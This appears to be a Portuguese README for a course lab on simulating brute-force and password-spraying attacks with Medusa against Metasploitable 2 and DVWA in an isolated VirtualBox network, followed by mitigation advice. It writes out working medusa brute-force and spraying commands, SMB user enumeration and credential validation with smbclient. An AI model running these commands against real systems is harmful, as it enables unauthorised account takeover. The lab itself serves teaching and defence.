# **Simulação de Ataques de Força Bruta com Medusa e Kali Linux (DIO)**

Projeto prático desenvolvido em um ambiente controlado e local para o desafio da DIO, utilizando Kali Linux em um ambiente vulnerável (Metasploitable 2) para simular cenários de ataque de força bruta, password spraying e enumeração, além de exercitar medidas de prevenção e mitigação.

### Ferramentas no Kali Linux

| Ferramenta | Foco Principal | 
| ----- | ----- | 
| **Medusa** | Auditoria rápida e modular de login em rede (FTP, HTTP, SMB, etc.) — *foco deste projeto*. | 
| **Hydra** | Força bruta paralela em diversos protocolos de rede. | 
| **Ncrack** | Auditoria de autenticação de rede com foco em desempenho e precisão. | 
| **John the Ripper** | Quebra *offline* de hashes de senhas. | 
| **WPScan** | Scanner de vulnerabilidades e auditoria específica para WordPress. | 
| **Patator** | Ferramenta modular e flexível para testes de força bruta multiprotocolo. | 

## **Arquitetura do ambiente (VirtualBox)**

O laboratório foi configurado utilizando duas máquinas virtuais em uma rede interna isolada, garantindo que o alvo nunca fique exposto à internet ou à rede local física.

| Máquina Virtual | Função | Configuração de Rede | 
| ----- | ----- | ----- | 
| Kali Linux | Estação de auditoria | Host-Only | 
| Metasploitable 2 | Alvo vulnerável | Host-Only | 

### **Alcançando a VM vulnerável**

Após iniciar as VMs, validamos a conectividade e os serviços ativos a partir do Kali Linux:

```
ip a
ping -c 3 <IP_ALVO>
nmap -sV -p 21,80,139,445 <IP_ALVO>
```

## **Execução dos cenários práticos**

### **1. Criação de Wordlists e arquivos base:**

Foram criados arquivos simples de usuários (`wordlists_users.txt`) e senhas comuns (`wordlists_passwords.txt`) para simular listas utilizadas em testes de dicionário e *password spraying*.

### **2. Força Bruta em serviço FTP (`medusa`):**

Simulação de combinações de acesso contra o serviço FTP do Metasploitable 2:

```
medusa -h <IP_ALVO> -u msfadmin -P wordlists_passwords.txt -M ftp -t 4
```

### **3. Ataques de Força Bruta em formulários de login web (DVWA):**

Simulação automatizada no formulário de autenticação do **DVWA** (nível *Low*), demonstrando como a ausência de proteção anti-CSRF e *rate limiting* permite múltiplas tentativas automatizadas:

```
medusa -h <IP_ALVO> -u admin -P wordlists_passwords.txt -M http \
  -m DIR:/dvwa \
  -m FORM:"/dvwa/login.php" \
  -m DENY:"Login failed" \
  -t 2
```

### **4. Ataque em cadeia: enumeração SMB e Password Spraying:**

Simulando um cenário corporativo mal configurado:

1. **Enumeração de usuários para montar uma lista de contas válidas:**

   ```
   nmap --script smb-enum-users -p 445 <IP_ALVO>
   ```

2. **Password Spraying com Medusa:**

   ```
   medusa -h <IP_ALVO> -U wordlists_users.txt -p "password" -M smbnt -t 2
   ```

3. **Validação de acesso com smbclient:**

   Após identificar uma credencial válida, o acesso aos compartilhamentos é validado com:

   ```
   smbclient -L //<IP_ALVO> -U <USUARIO>
   ```

## **Recomendações de mitigação e prevenção**

1. **Autenticação Forte e MFA:** exigir senhas complexas e habilitar Autenticação Multifator (MFA) em todos os acessos críticos e remotos.

2. **Políticas de Bloqueio e Rate Limiting:** limitar tentativas de login por IP e por usuário, aplicando bloqueio progressivo e CAPTCHAs em formulários web.

3. **Proteção Web (Anti-CSRF):** implementar tokens anti-CSRF únicos por requisição e gerenciamento seguro de sessão.

4. **Hardening de Serviços:** desabilitar protocolos legados/inseguros (como FTP em texto claro e SMBv1); preferir SFTP/SSH com chaves.

5. **Princípio do Menor Privilégio:** restringir permissões de compartilhamentos SMB e desativar contas padrão ou inativas.
